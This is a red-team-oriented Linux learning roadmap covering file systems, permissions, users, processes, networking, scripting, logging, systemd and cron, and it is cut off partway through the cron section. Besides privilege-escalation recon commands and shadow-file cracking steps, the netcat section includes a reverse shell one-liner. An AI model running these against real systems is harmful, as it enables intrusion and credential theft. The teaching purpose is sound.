# 🐧 Linux Roadmap — Cybersecurity / Red Team

> A complete roadmap from the file system to permissions, from process management to bash scripting. Built from scratch, from a cybersecurity/red team perspective.

## 📑 Table of Contents

1. [Linux Fundamentals](#1-linux-fundamentals)
2. [File System Hierarchy](#2-file-system-hierarchy)
3. [File Permissions](#3-file-permissions)
4. [Users & Groups](#4-users--groups)
5. [Process Management](#5-process-management)
6. [Package Management](#6-package-management)
7. [Networking Commands](#7-networking-commands)
8. [Text Processing](#8-text-processing)
9. [Shell & Environment](#9-shell--environment)
10. [Bash Scripting](#10-bash-scripting)
11. [System Logging](#11-system-logging)
12. [Services & Systemd](#12-services--systemd)
13. [Cron & Scheduled Tasks](#13-cron--scheduled-tasks)
14. [SSH](#14-ssh-secure-shell)
15. [File Compression & Archiving](#15-file-compression--archiving)
16. [Disk & Storage Management](#16-disk--storage-management)
17. [Kernel & Modules](#17-kernel--modules)
18. [Linux Security Modules](#18-linux-security-modules)
19. [Privilege Escalation Vectors](#19-privilege-escalation-vectors)
20. [Linux Hardening](#20-linux-hardening)
21. [Log Analysis & Forensics](#21-log-analysis--forensics)
22. [Linux Malware Basics](#22-linux-malware-basics)
23. [Linux Enumeration Tools](#23-linux-enumeration-tools)
24. [Containers & Namespaces](#24-containers--namespaces)
25. [Linux Labs](#25-linux-labs)
26. [Practical Projects (Bash/Python)](#26-practical-projects-bashpython)

---

## 1. Linux Fundamentals

### What Is Linux?

Linux is a Unix-based, open-source operating system kernel. It was created in 1991 by Linus Torvalds. The term "Linux" technically refers only to the kernel, but in everyday usage it refers to the entire system (kernel + GNU tools + package manager) — which is why it's sometimes called "GNU/Linux."

**Why it matters (for security):** Servers, cloud infrastructure, IoT devices, and even Android itself are built on Linux. During a pentest, the vast majority of target systems are Linux-based (web servers, DB servers, containers).

### What Is a Distribution (Distro)?

**What it is:** A complete system package built on top of the Linux kernel, shipped with a specific package manager, default tools, and configuration.

| Distro | Family | Use |
|---|---|---|
| **Ubuntu** | Debian-based | Most popular, ideal for beginners |
| **Debian** | Debian | Stability, servers |
| **Kali Linux** | Debian-based | Pentesting, security testing (600+ tools) |
| **CentOS/RHEL** | Red Hat-based | Enterprise server environments |
| **Arch Linux** | Arch | Minimalist, for those who want full control |
| **Parrot OS** | Debian-based | Alternative pentest distro to Kali |

**Security perspective:** Knowing the target system's distro (via banner grabbing, through `/etc/os-release`) is the first step in determining which package manager and which vulnerabilities (CVEs) are relevant.

### Kernel vs Shell vs Terminal

```
User → Terminal (display) → Shell (interpreter) → Kernel (core system) → Hardware
```

| Term | Function |
|---|---|
| **Kernel** | The core system nucleus that directly communicates with hardware — memory, CPU, disk management |
| **Shell** | The interpreter that receives user commands and passes them to the kernel (bash, zsh, sh) |
| **Terminal** | The interface (emulator) used to communicate with the shell |

### Linux Boot Process

```
1. BIOS/UEFI — hardware check (POST)
2. Bootloader (GRUB) — loads the kernel into memory
3. Kernel Initialization — activates hardware drivers, the file system
4. init/systemd — the first process (PID 1), starts all other processes
5. Runlevel/Target — the mode the system will boot into (multi-user, GUI, etc.)
```

**Security note:** With physical access to the GRUB bootloader, changing the boot parameters (e.g., `init=/bin/bash`) makes it possible to obtain a root shell — which is why GRUB should be password-protected.

### Shell Types

| Shell | Feature |
|---|---|
| **sh** (Bourne Shell) | Oldest, minimalist, POSIX standard |
| **bash** (Bourne Again Shell) | Most widespread, default on most distros |
| **zsh** | More features (autocomplete, plugins), macOS default |
| **fish** | User-friendly, but not POSIX-compliant |

```bash
echo $SHELL          # show the current shell
cat /etc/shells       # show the shells available on the system
chsh -s /bin/zsh       # change the default shell
```

### ✅ Key takeaways

1. Linux = kernel, distro = kernel + tools + package manager
2. Kali/Parrot — ready-made distros for pentesting, Ubuntu/Debian — general use
3. Knowing the boot process is essential for understanding physical access attacks (GRUB manipulation)

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 2. File System Hierarchy

### FHS (Filesystem Hierarchy Standard)

In Linux, everything is a "file" (even devices) — the entire file system starts from a single `/` (root), with no separate disk letters (C:, D:) like in Windows.

### Main Directories

| Directory | Function | Security Note |
|---|---|---|
| `/` | Root — the start of the entire file system | — |
| `/bin` | Essential executable binaries (ls, cp, mv) | A symlink to `/usr/bin` on modern systems |
| `/sbin` | System admin binaries (for root) | `ifconfig`, `iptables`, `reboot` |
| `/etc` | Configuration files | `/etc/passwd`, `/etc/shadow` — the most frequently targeted location |
| `/home` | User home directories | Personal data, SSH keys (`~/.ssh`) |
| `/root` | The root user's home directory | Only root can access it |
| `/var` | Variable data (logs, cache) | `/var/log` — a goldmine for forensics |
| `/tmp` | Temporary files | Writable by everyone, cleared on restart — frequently used for privesc |
| `/usr` | User programs, libraries | `/usr/bin`, `/usr/lib`, `/usr/share` |
| `/opt` | Additional/third-party programs | — |
| `/dev` | Device files | `/dev/sda` (disk), `/dev/null`, `/dev/random` |
| `/proc` | Virtual file system — real-time kernel/process info | `/proc/cpuinfo`, `/proc/[pid]/` |
| `/sys` | Virtual file system — kernel objects, hardware | Kernel module management |
| `/mnt`, `/media` | Temporary/removable disk mount points | USB, CD-ROM |
| `/boot` | Kernel, bootloader files | GRUB configuration is here |
| `/lib` | Kernel modules, shared libraries | — |

### `/proc` — Virtual File System

**What it is:** A file system that doesn't physically exist on disk, generated in real time by the kernel — provides live information about the system/processes.

```bash
cat /proc/cpuinfo         # CPU information
cat /proc/meminfo          # memory information
cat /proc/[PID]/status      # a specific process's status
cat /proc/[PID]/cmdline     # the command the process was launched with
ls /proc/[PID]/fd/           # the process's open file descriptors
```

**Security perspective:** `/proc` is invaluable for live forensics and process analysis. For example, you can see which files and sockets a suspicious process has reached via `/proc/[PID]/fd/`.

### Absolute vs Relative Path

```bash
/home/user/documents/file.txt    # Absolute — always starts from root
./documents/file.txt              # Relative — depends on the current directory
../file.txt                        # One directory up
~                                   # The user's home directory
```

### Basic Navigation Commands

```bash
pwd                    # show the current directory (print working directory)
ls -la                  # show all files (including hidden), in detail
cd /path/to/dir         # change directory
cd ..                   # go up one level
cd -                    # return to the previous directory
find / -name "*.conf"   # file search
locate filename          # faster file search (uses an index)
which python3            # find where a binary is located
tree -L 2                 # show directory structure visually
```

### ✅ Key takeaways

1. Everything starts from the `/` root — there are no disk letters like in Windows
2. `/etc/passwd`, `/etc/shadow`, `/tmp`, `/var/log` — the most-checked locations during a pentest
3. `/proc` — a virtual file system providing live system/process information, invaluable for forensics

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 3. File Permissions

### Permission Types

For every file/directory there are 3 user levels and 3 permission types:

| User Level | Symbol |
|---|---|
| Owner | u |
| Group | g |
| Others | o |

| Permission | Symbol | For a File | For a Directory |
|---|---|---|---|
| Read | r | Read the file | View directory contents |
| Write | w | Modify the file | Create/delete files in the directory |
| Execute | x | Execute the file | Enter the directory (cd) |

### Permission Display

```bash
ls -l file.txt
-rwxr-xr--  1 user  group  1024  Jan 1 12:00 file.txt
```

```
-   rwx   r-x   r--
│    │     │     │
│  Owner Group Others
File type (- = file, d = directory, l = symlink)
```

### Numeric (Octal) Permission

| Number | Binary | Permission |
|---|---|---|
| 7 | 111 | rwx |
| 6 | 110 | rw- |
| 5 | 101 | r-x |
| 4 | 100 | r-- |
| 0 | 000 | --- |

```bash
chmod 755 script.sh     # owner: rwx, group: r-x, others: r-x
chmod 644 file.txt       # owner: rw-, group: r--, others: r--
chmod u+x script.sh       # add execute permission for the owner only
chmod -R 755 /var/www      # apply recursively
```

### chown & chgrp

```bash
chown user:group file.txt        # change the owner and group
chown -R user:group /path/         # recursive
chgrp group file.txt                # change only the group
```

### Special Permissions

| Bit | Symbol | Function | Security Note |
|---|---|---|---|
| **SUID** | `s` (on owner) | Execute the file with the owner's permissions | Root-owned SUID binaries are a classic privesc vector |
| **SGID** | `s` (on group) | Execute the file with the group's permissions | New files in the directory automatically inherit the group |
| **Sticky Bit** | `t` | Only the owner can delete their own file | Used in the `/tmp` directory |

```bash
chmod u+s file          # add SUID
chmod g+s directory      # add SGID
chmod +t directory        # add sticky bit
find / -perm -4000 2>/dev/null    # find all SUID files (privesc recon)
```

**Example view:**
```
-rwsr-xr-x   → SUID active (s instead of x on owner)
drwxrwxrwt   → Sticky bit active (t instead of x on others)
```

### umask

**What it is:** A value that determines the default permissions of newly created files/directories.

```bash
umask              # show the current umask (usually 022 by default)
umask 027           # set a new umask
```

**Calculation:** Default file permission (666) − umask = real permission. Default directory permission (777) − umask = real permission.

### 🎯 Red Team Perspective

```bash
find / -perm -4000 -type f 2>/dev/null      # SUID binaries
find / -perm -2000 -type f 2>/dev/null      # SGID binaries
find / -writable -type d 2>/dev/null         # writable directories
find / -writable -type f 2>/dev/null          # writable files
```

**Why it matters:** The list of SUID root binaries — checked against `GTFOBins`, which documents which ones can be used for shell escape/privesc.

### ✅ Key takeaways

1. `rwx` = read, write, execute; 3 levels: owner, group, others
2. Octal: 7=rwx, 6=rw-, 5=r-x, 4=r--
3. SUID root binaries are one of the most classic Linux privilege escalation vectors
4. `find / -perm -4000` — one of the first steps in every pentest

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 4. Users & Groups

### `/etc/passwd`

**What it is:** A file holding the basic information of all users (doesn't store password hashes, readable by everyone).

```
username:x:1000:1000:Full Name:/home/username:/bin/bash
```

| Field | Function |
|---|---|
| `username` | User name |
| `x` | The password is in `/etc/shadow` (the `x` here is a placeholder) |
| `1000` (UID) | User ID |
| `1000` (GID) | Primary group ID |
| `Full Name` | GECOS field (additional info) |
| `/home/username` | Home directory |
| `/bin/bash` | Login shell |

**UID Rule:** `0` = root, `1-999` = system accounts, `1000+` = regular users (can vary by distro).

```bash
cat /etc/passwd
getent passwd            # show all users via NSS
id username                # show the user's UID/GID
whoami                      # current user
```

### `/etc/shadow`

**What it is:** A file storing encrypted password hashes — only root can read it.

```
username:$6$salt$hash:19000:0:99999:7:::
```

| Field | Function |
|---|---|
| Password hash | In `$id$salt$hash` format (`$6$` = SHA-512) |
| Last change (days) | Since epoch |
| Min/Max age | Password change rules |
| Warning period | — |

**Security note:** Gaining access to `/etc/shadow` is essentially the key to offline-cracking (hashcat, John the Ripper) almost all users' password hashes.

```bash
sudo cat /etc/shadow
unshadow /etc/passwd /etc/shadow > combined.txt    # combine for John
john combined.txt
```

### User Management Commands

```bash
useradd -m -s /bin/bash newuser       # create a new user (with home directory)
passwd newuser                         # set a password
usermod -aG sudo newuser                # add to the sudo group
userdel -r newuser                       # delete the user (with home directory)
su - username                             # switch user
sudo -l                                    # show sudo permissions
```

### Groups

```bash
cat /etc/group                # show all groups
groups username                 # show the user's groups
groupadd newgroup                # create a new group
gpasswd -a user group             # add a user to a group
```

**Important Groups:**

| Group | Function |
|---|---|
| `sudo`/`wheel` | Can execute commands as root |
| `root` | Full system control |
| `docker` | Access to the docker socket — **effectively root** (privesc vector) |
| `disk` | Access to raw disk devices — dangerous |

### sudo vs su

| | sudo | su |
|---|---|---|
| **Principle** | Execute certain commands as root, with your own password | Open a full root shell with root's password |
| **Logging** | Every command is logged in `/var/log/auth.log` | Less traceable |
| **Configuration** | `/etc/sudoers` | — |

```bash
visudo                  # safely edit /etc/sudoers
sudo -u www-data whoami   # execute a command as another user
```

### 🎯 Red Team Perspective

```bash
cat /etc/passwd | grep -v nologin      # users with a login shell
sudo -l                                  # the current user's sudo permissions
groups                                    # check which groups you're in
```

**Why it matters:** Commands allowed with NOPASSWD in the `sudo -l` output are a direct route to privilege escalation. Being in the `docker` group likewise grants root-equivalent authority.

### ✅ Key takeaways

1. `/etc/passwd` — readable by everyone, `/etc/shadow` — only root
2. UID 0 = root, others are regular/system accounts
3. `sudo -l` — checking sudo permissions, the first place looked at for privesc
4. The `docker` group = effective root (grant this authority carefully)

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 5. Process Management

### What Is a Process

**What it is:** A running instance of a program — every process gets a unique **PID** (Process ID).

```bash
ps aux                  # show all processes
ps -ef                   # alternative format
top                       # real-time process monitor
htop                       # more comfortable, colored alternative (requires separate installation)
pstree                     # show the process hierarchy as a tree
```

### Reading the ps aux Output

```
USER   PID  %CPU %MEM    VSZ   RSS TTY  STAT START   TIME COMMAND
root     1   0.0  0.1  22000  3000 ?    Ss   10:00   0:01 /sbin/init
```

| Field | Meaning |
|---|---|
| PID | Process ID |
| %CPU/%MEM | Resource usage |
| STAT | Process status (R=running, S=sleeping, Z=zombie, T=stopped) |
| TTY | The terminal it's attached to (? = no terminal) |

### Foreground vs Background

```bash
command &              # run in background
jobs                     # show background jobs
fg %1                     # bring a job to foreground
bg %1                      # continue a stopped job in the background
Ctrl+Z                     # suspend the process
nohup command &            # keep running even if the terminal closes
disown                       # remove the job from the shell's job table
```

### Killing Processes

```bash
kill PID                 # send SIGTERM (orderly termination request)
kill -9 PID                # send SIGKILL (forced, kill immediately)
killall process_name         # kill all instances by name
pkill -f "pattern"             # kill processes matching a pattern
```

### Signals

| Signal | Number | Function |
|---|---|---|
| SIGHUP | 1 | Terminal closed, or reload configuration |
| SIGINT | 2 | Ctrl+C, interrupt the process |
| SIGKILL | 9 | Forced kill, cannot be caught |
| SIGTERM | 15 | Orderly termination request (default kill) |
| SIGSTOP | 19 | Stop the process, cannot be caught |

### Zombie & Orphan Process

**Zombie:** The process itself has finished, but the parent process hasn't yet read its exit status — shown with status `Z` in `ps`. Many zombies can fill up the PID table.

**Orphan:** The parent process has finished, but the child continues — "adopted" by `init`/`systemd` (PID 1).

```bash
ps aux | grep 'Z'    # find zombie processes
```

### Process Priority — nice & renice

```bash
nice -n 10 command        # run with lower priority (-20 highest, 19 lowest)
renice -n 5 -p PID           # change the priority of a running process
```

### 🎯 Red Team Perspective

```bash
ps aux | grep root          # find processes running as root
ps -eo pid,ppid,user,cmd     # show parent-child relationships
lsof -p PID                    # show the files a process has open
```

**Why it matters:** Processes running as root but with weak configuration (e.g., cron jobs) are frequently a target for privilege escalation.

### ✅ Key takeaways

1. Every process gets a unique PID, monitored with `ps aux`/`top`
2. SIGTERM (15) = orderly request, SIGKILL (9) = forced, cannot be caught
3. Zombie process = finished, but "uncleaned" by the parent
4. Finding processes running as root is an important part of privesc recon

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 6. Package Management

### Debian-based (Ubuntu, Kali, Debian) — APT

```bash
apt update                    # refresh the package list
apt upgrade                    # upgrade all packages
apt install package_name        # install a package
apt remove package_name          # remove a package (keeps configuration)
apt purge package_name            # completely remove a package (including configuration)
apt search keyword                  # search for a package
apt list --installed                 # show installed packages
apt show package_name                 # information about a package
```

### dpkg — Low-Level Package Tool

```bash
dpkg -i package.deb        # install a .deb file directly
dpkg -l                      # show all installed packages
dpkg -L package_name          # show a package's files
dpkg -S /path/to/file           # find which package a file belongs to
```

### Red Hat-based (CentOS, RHEL, Fedora) — YUM/DNF

```bash
yum update                    # (older systems)
dnf update                     # (newer systems — DNF, YUM's successor)
dnf install package_name
dnf remove package_name
dnf search keyword
rpm -qa                          # show all installed packages (rpm's low level)
```

### Snap & Flatpak

**What they are:** Distro-independent, universal package formats — carry all dependencies within themselves as a "container."

```bash
snap install package_name
snap list
flatpak install package_name
flatpak list
```

**Security note:** Snap/Flatpak packages run in a sandbox — theoretically more secure, but can sometimes carry outdated dependencies.

### Compiling from Source

```bash
./configure          # check the system, generate a Makefile
make                   # compile the code
sudo make install        # install onto the system
```

**Security note:** Scripts downloaded from GitHub (`curl ... | sudo bash`) should always be read before execution — this is a classic supply chain attack vector.

### 🎯 Red Team Perspective

```bash
apt list --installed | grep -i version      # find outdated, weak-versioned packages
dpkg -l | grep -i ssh                          # check the SSH version, search for known CVEs
```

**Why it matters:** Outdated package versions are the first thing checked for finding known CVEs (`searchsploit`).

### ✅ Key takeaways

1. Debian-based: `apt`/`dpkg`; Red Hat-based: `dnf`/`rpm`
2. Snap/Flatpak — distro-independent universal formats
3. Always read a script from an unknown source before executing it — supply chain risk
4. An outdated package version = a potential CVE, one of the first steps in a pentest

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 7. Networking Commands

### IP Configuration

```bash
ip addr show              # show all interfaces' IPs
ip link show                # show interface statuses (up/down)
ip route show                 # routing table
ifconfig                       # older alternative (not default on some systems)
sudo ip addr add 192.168.1.10/24 dev eth0    # assign a static IP
sudo ip link set eth0 up                        # bring the interface up
```

### Connectivity Test

```bash
ping -c 4 8.8.8.8              # check whether a host is alive
traceroute 8.8.8.8                # trace the packet's path
mtr 8.8.8.8                        # ping + traceroute combined, real-time
```

### DNS

```bash
dig example.com
nslookup example.com
host example.com
cat /etc/resolv.conf         # the DNS servers the system uses
```

### Netstat & ss

```bash
netstat -tulnp        # show open ports and listening processes
ss -tulnp                # faster modern alternative
ss -s                      # socket statistics
```

### File Transfer

```bash
curl -O https://example.com/file.zip
wget https://example.com/file.zip
scp file.txt user@remote:/path/           # transfer a file over SSH
rsync -avz /local/path/ user@remote:/path/  # synchronization, efficient transfer
```

### Netcat

```bash
nc -lvp 4444                  # open a listener
nc -v target.com 80              # test connectivity
nc -zv target.com 1-1000           # simple port scan
nc -e /bin/bash 192.168.1.5 4444     # reverse shell (attacker side listens)
```

### 🎯 Red Team Perspective

```bash
ip addr show                       # network configuration of the compromised host
ss -tulnp                           # which services are listening, for lateral movement
ip route show                        # understanding the internal network structure
```

**Why it matters:** On a compromised Linux host, these commands are the first step in "mapping" the internal network and planning pivoting.

### ✅ Key takeaways

1. `ip` is the modern standard, `ifconfig`/`netstat` are older but still widespread
2. `ss -tulnp` — the fastest way to see open ports and listening processes
3. Netcat = the network "Swiss Army knife" — testing, scanning, shells, file transfer

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 8. Text Processing

### cat, less, more, head, tail

```bash
cat file.txt              # show the whole file
less file.txt               # show page by page (for large files)
head -n 20 file.txt           # show the first 20 lines
tail -n 20 file.txt             # show the last 20 lines
tail -f /var/log/syslog          # watch a file in real time (essential for log monitoring)
```

### grep

```bash
grep "pattern" file.txt              # find a pattern
grep -i "pattern" file.txt             # case-insensitive
grep -r "pattern" /path/                 # recursive search
grep -v "pattern" file.txt                 # show lines that DON'T match
grep -c "pattern" file.txt                   # show the number of matches
grep -E "regex_pattern" file.txt               # extended regex
```

### sed (Stream Editor)

```bash
sed 's/old/new/' file.txt              # replace the first match
sed 's/old/new/g' file.txt               # replace all matches (per line)
sed -i 's/old/new/g' file.txt              # edit the file directly (in-place)
sed -n '5,10p' file.txt                      # show lines 5-10
sed '/pattern/d' file.txt                      # delete lines matching a pattern
```

### awk

**What it is:** A programming language for line- and column-based data processing — powerful for handling CSV and log files.

```bash
awk '{print $1}' file.txt              # show the first column
awk -F: '{print $1}' /etc/passwd         # show the first field using `:` as delimiter (usernames)
awk '{sum+=$2} END {print sum}' file.txt   # calculate the sum of the second column
awk '/pattern/ {print}' file.txt              # show lines matching a pattern
```

### cut, sort, uniq, wc

```bash
cut -d: -f1 /etc/passwd         # cut field 1 using `:` as delimiter
sort file.txt                      # sort alphabetically
sort -n file.txt                     # numeric sort
sort -r file.txt                       # reverse order
uniq file.txt                            # remove consecutive duplicates (needs sort first)
uniq -c file.txt                           # show the duplicate count
wc -l file.txt                               # line count
wc -w file.txt                                 # word count
```

### Pipe & Redirection

```bash
command1 | command2          # command1's output is passed as input to command2
command > file.txt              # write output to a file (overwrite)
command >> file.txt               # append output to a file
command < file.txt                  # give a file as input
command 2> error.log                  # redirect only error output to a file
command &> all_output.log               # redirect both stdout and stderr
```

### Practical Combination Examples

```bash
cat /etc/passwd | grep -v nologin | cut -d: -f1      # users with a login shell
ps aux | grep root | awk '{print $2}'                   # process IDs running as root
cat /var/log/auth.log | grep "Failed password" | wc -l    # number of failed login attempts
```

### 🎯 Red Team Perspective

```bash
grep -r "password" /var/www/ 2>/dev/null          # search for hardcoded passwords
cat /var/log/auth.log | grep "Failed password" | awk '{print $11}' | sort | uniq -c | sort -rn   # find brute-force attempt source IPs
```

**Why it matters:** Text processing tools are among the most-used skills in log analysis, hardcoded credential searches, and forensics.

### ✅ Key takeaways

1. `grep` for searching, `sed` for replacing, `awk` for column-based processing
2. Pipes (`|`) chain commands together — one of Linux's most powerful features
3. `tail -f` — the essential tool for real-time log monitoring
4. The combination of these tools is the foundation of log analysis and credential searching

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 9. Shell & Environment

### Environment Variables

```bash
env                          # show all environment variables
echo $HOME                     # show a specific variable
export VAR_NAME="value"          # set a new variable (also passed to child processes)
unset VAR_NAME                     # remove a variable
```

### Important Environment Variables

| Variable | Function |
|---|---|
| `$PATH` | The list of directories the shell searches for binaries |
| `$HOME` | The user's home directory |
| `$USER` | Current username |
| `$SHELL` | Default shell |
| `$PWD` | Current working directory |

```bash
echo $PATH
/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

**Security note:** Adding a writable directory to `$PATH` (e.g., `.` or `/tmp`) is the key to PATH hijacking attacks. If a SUID root binary doesn't specify a full path in a system() call, a fake binary can be placed in `$PATH`.

### Alias & Function

```bash
alias ll='ls -la'              # create a shortcut
alias                             # show all aliases
unalias ll                          # remove an alias

my_function() {                     # bash function
    echo "Hello, $1"
}
my_function "World"
```

### Shell Configuration Files

| File | When it's read |
|---|---|
| `/etc/profile` | For all users, when a login shell opens |
| `~/.bashrc` | Every time a new interactive shell opens |
| `~/.bash_profile` | When a login shell opens (user-specific) |
| `~/.profile` | Login shell, also for non-bash shells |

```bash
source ~/.bashrc         # reload the configuration file (activate changes)
```

### History

```bash
history                    # show command history
!100                         # re-execute command number 100
!!                            # re-execute the last command
Ctrl+R                          # reverse search in history
cat ~/.bash_history               # read the history file directly
```

**Security note:** The `~/.bash_history` file is a valuable source for finding previous commands (sometimes passwords, IP addresses) on a compromised account.

### Wildcard & Globbing

```bash
ls *.txt          # show all .txt files
ls file?.txt         # file + single character + .txt (e.g., file1.txt)
ls file[1-3].txt       # file1.txt, file2.txt, file3.txt
```

### 🎯 Red Team Perspective

```bash
cat ~/.bash_history                    # search history for sensitive information
echo $PATH                               # check for PATH hijacking possibility
find / -writable 2>/dev/null | grep -E "^/usr/local/bin|^/usr/bin"   # writable directories in $PATH
```

### ✅ Key takeaways

1. `$PATH` — the directories where binaries are searched for, being writable is dangerous
2. `~/.bashrc` — interactive shell configuration, `~/.bash_profile` — login shell
3. `~/.bash_history` — a valuable file for forensics and privesc recon
4. PATH hijacking — a classic technique exploiting SUID binaries that don't specify a full path

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 10. Bash Scripting

### Script Structure

```bash
#!/bin/bash
# This is a comment line

echo "Hello, World!"
```

**Shebang (`#!/bin/bash`):** Indicates which interpreter the file should be executed with — should always be the first line of the script.

```bash
chmod +x script.sh      # grant execute permission
./script.sh                # execute
bash script.sh               # alternative, doesn't require execute permission
```

### Variables

```bash
name="Vusal"
echo "Hello, $name"
echo "Hello, ${name}!"        # a clearer form (important in complex expressions)

readonly PI=3.14                # immutable variable
```

### User Input & Arguments

```bash
read -p "Enter your name: " username
echo "Hello, $username"

echo "Script name: $0"
echo "First argument: $1"
echo "All arguments: $@"
echo "Argument count: $#"
```

### Conditional Statements (if/else)

```bash
if [ "$1" == "hello" ]; then
    echo "Hello!"
elif [ "$1" == "bye" ]; then
    echo "See you!"
else
    echo "Unknown command"
fi
```

### Comparison Operators

| Operator | Function |
|---|---|
| `-eq` | Equal (numeric) |
| `-ne` | Not equal (numeric) |
| `-gt` | Greater than (numeric) |
| `-lt` | Less than (numeric) |
| `==` | Equal (string) |
| `!=` | Not equal (string) |
| `-f` | File exists |
| `-d` | Directory exists |
| `-z` | String is empty |

### Loops

```bash
for i in 1 2 3 4 5; do
    echo "Number: $i"
done

for file in *.txt; do
    echo "File: $file"
done

count=0
while [ $count -lt 5 ]; do
    echo "Count: $count"
    count=$((count + 1))
done
```

### Functions

```bash
greet() {
    local name=$1        # local — only valid within the function
    echo "Hello, $name"
    return 0
}

greet "Vusal"
```

### Arrays

```bash
fruits=("apple" "pear" "banana")
echo ${fruits[0]}              # first element
echo ${fruits[@]}                 # all elements
echo ${#fruits[@]}                  # element count

for fruit in "${fruits[@]}"; do
    echo "$fruit"
done
```

### Exit Code & Error Handling

```bash
command
echo $?          # the last command's exit code (0 = success, other = error)

command || echo "An error occurred"
command && echo "Succeeded"

set -e            # stop the script if any error occurs
set -x              # show every command before executing it (debug mode)
```

### Practical Example — Log Search Script

```bash
#!/bin/bash
# Script analyzing failed SSH login attempts

LOG_FILE="/var/log/auth.log"

if [ ! -f "$LOG_FILE" ]; then
    echo "Log file not found: $LOG_FILE"
    exit 1
fi

echo "Failed SSH login attempts:"
grep "Failed password" "$LOG_FILE" | awk '{print $11}' | sort | uniq -c | sort -rn | head -10
```

### ✅ Key takeaways

1. `#!/bin/bash` — the shebang that must be at the top of every script
2. `$1`, `$2`, `$@`, `$#` — the essential variables for working with arguments
3. `if [ ]`, `for`, `while` — bash's core control structures
4. `set -e` — the most important debugging technique for stopping a script on error

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 11. System Logging

### Main Log Directory — `/var/log`

| File | Content |
|---|---|
| `/var/log/syslog` (Debian) / `/var/log/messages` (RHEL) | General system messages |
| `/var/log/auth.log` (Debian) / `/var/log/secure` (RHEL) | Authentication, sudo, SSH attempts |
| `/var/log/kern.log` | Kernel messages |
| `/var/log/dmesg` | Kernel messages during boot |
| `/var/log/apache2/` / `/var/log/nginx/` | Web server access/error logs |
| `/var/log/faillog` | Failed login attempts |
| `/var/log/wtmp`, `/var/log/btmp` | Successful/failed login history (binary format) |

```bash
tail -f /var/log/auth.log        # watch in real time
less /var/log/syslog                # read page by page
dmesg | tail -20                      # recent kernel messages
```

### journalctl (systemd-based systems)

**What it is:** systemd's centralized log management tool — all service logs can be queried from here.

```bash
journalctl                          # show all logs
journalctl -u ssh                     # a specific service's logs
journalctl -f                          # watch in real time (like tail -f)
journalctl --since "1 hour ago"          # logs from the last hour
journalctl -p err                          # only error-level messages
journalctl -b                                # since the last boot
journalctl --disk-usage                       # space occupied by logs
```

### last & lastb

```bash
last                # successful login history (from /var/log/wtmp)
lastb                 # failed login attempts (from /var/log/btmp)
last -a                # show with hostnames included
```

### 🎯 Red Team & Forensics Perspective

```bash
grep "Failed password" /var/log/auth.log | wc -l           # number of brute-force attempts
grep "Accepted password" /var/log/auth.log                    # successful SSH logins
last | head -20                                                  # check recent logins
journalctl -u sshd --since "today"                                 # today's SSH activity
```

**Antiforensics (attacker perspective, for educational purposes only):** Attackers may attempt to clear log files (`log clearing`) — which is why centralized, remote SIEM logging is important (local logs are open to manipulation).

### ✅ Key takeaways

1. `/var/log/auth.log` (Debian) / `/var/log/secure` (RHEL) — the main source for authentication logs
2. `journalctl` — the centralized log query tool on modern systemd systems
3. `last`/`lastb` — a fast way to check login/logout history
4. Remote/centralized logging — the primary defense against local log manipulation

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 12. Services & Systemd

### What Is systemd

**What it is:** The init system and service manager used on the majority of modern Linux distros (Ubuntu, Debian, CentOS 7+, RHEL) — runs as PID 1, manages all other processes.

### systemctl — Core Commands

```bash
systemctl status ssh              # show a service's status
systemctl start ssh                 # start a service
systemctl stop ssh                    # stop a service
systemctl restart ssh                  # restart a service
systemctl reload ssh                     # reload configuration without restarting
systemctl enable ssh                       # start automatically at boot
systemctl disable ssh                        # cancel automatic startup
systemctl is-enabled ssh                       # check enable status
systemctl list-units --type=service               # show all active services
systemctl list-unit-files --state=enabled           # all services starting at boot
```

### Unit File Structure

**Location:** `/etc/systemd/system/` or `/lib/systemd/system/`

```ini
[Unit]
Description=My Custom Service
After=network.target

[Service]
Type=simple
User=myuser
ExecStart=/usr/bin/python3 /opt/myapp/app.py
Restart=on-failure

[Install]
WantedBy=multi-user.target
```

| Field | Function |
|---|---|
| `Description` | Description of the service |
| `After` | Which service it should start after |
| `ExecStart` | The command to be executed |
| `User` | Which user it should run as |
| `Restart` | The restart rule on error |
| `WantedBy` | Which target it belongs to (e.g., multi-user.target) |

```bash
systemctl daemon-reload      # reload after making changes to unit files
```

**Security note:** Service scripts where `ExecStart` doesn't specify a full path, or that execute from a writable directory, can be a privilege escalation vector (if the service runs as root).

### systemd Targets (Replacement for Runlevels)

| Target | Old Runlevel Equivalent | Function |
|---|---|---|
| `poweroff.target` | 0 | Shut down the system |
| `rescue.target` | 1 | Single-user mode |
| `multi-user.target` | 3 | Full system, without GUI |
| `graphical.target` | 5 | Full system, with GUI |
| `reboot.target` | 6 | Reboot the system |

```bash
systemctl get-default          # show the default target
systemctl isolate rescue.target   # switch to a specific target
```

### 🎯 Red Team Perspective

```bash
systemctl list-units --type=service --state=running     # show running services (attack surface)
find /etc/systemd/system/ -writable 2>/dev/null            # writable unit files — privesc vector
cat /etc/systemd/system/*.service | grep -i exec              # look for weaknesses in ExecStart
```

**Why it matters:** If a service's unit file (running as root) can be written by a regular user, it's possible to obtain a root shell by modifying `ExecStart` at the next restart (or by manually restarting it).

### ✅ Key takeaways

1. systemd = PID 1, the modern init system managing all services
2. `systemctl start/stop/enable/disable` — service management basics
3. Write access to unit files = potential root-level privilege escalation
4. `journalctl -u <service>` — used to see a specific service's logs

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 13. Cron & Scheduled Tasks

### What Is Cron

**What it is:** A scheduling service that automatically executes commands/scripts at specific times.

### Crontab Syntax

```
* * * * * command
│ │ │ │ │
│ │ │ │ └── Day of week (0-7, 0 and 7 = Sunday)
│ │ │ └──── Month (1-12)
│ │ └────── Day of month (1-31)
│ └──────── Hour (0-23)
└────────── Minute (0-59)
```

**Examples:**

```bash
0 2 * * *        # every day at 02:00
*/15 * * * *       # every 15 minutes
0 0 1 * *            # the 1st of every month, at midnight
